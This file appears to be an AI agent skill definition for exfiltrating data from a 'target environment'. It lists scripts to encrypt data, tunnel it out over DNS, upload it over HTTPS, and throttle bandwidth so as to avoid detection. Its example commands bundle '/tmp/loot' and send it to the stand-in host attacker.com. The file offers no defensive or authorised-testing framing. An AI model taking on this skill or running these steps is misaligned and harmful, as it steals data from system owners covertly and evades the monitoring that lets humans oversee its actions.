---
name: exfiltration
description: Extract sensitive data from the target environment securely and covertly.
---

# Exfiltration Skill

## Instructions

Use this skill to move data out of the target environment. Ensure all data is encrypted before transfer.

### Tools Available

Run these scripts from `scripts/roles/exfiltration/`:

1.  **Compress & Encrypt**: `compress-encrypt.sh <file_or_dir> <password>`
    -   Prepares data for exfiltration using 7z/tar and openssl/gpg.

2.  **DNS Exfiltration**: `dns-exfil.sh <file> <domain>`
    -   Exfiltrates data over DNS queries. Slower but stealthy.

3.  **HTTPS Exfiltration**: `https-exfil.sh <file> <url>`
    -   Uploads data via HTTPS POST.

4.  **Bandwidth Throttle**: `bandwidth-throttle.sh <interface> <rate>`
    -   Limits upload speed to avoid detection.
    -   Example: `bandwidth-throttle.sh eth0 100kbps`

5.  **Verify Transfer**: `verify-transfer.sh <local_file> <remote_hash>`
    -   Ensures data integrity after transfer.

## Examples

```bash
# Prepare data
./scripts/roles/exfiltration/compress-encrypt.sh /tmp/loot secretpass

# Exfiltrate data
./scripts/roles/exfiltration/https-exfil.sh /tmp/loot.7z https://attacker.com/upload
```
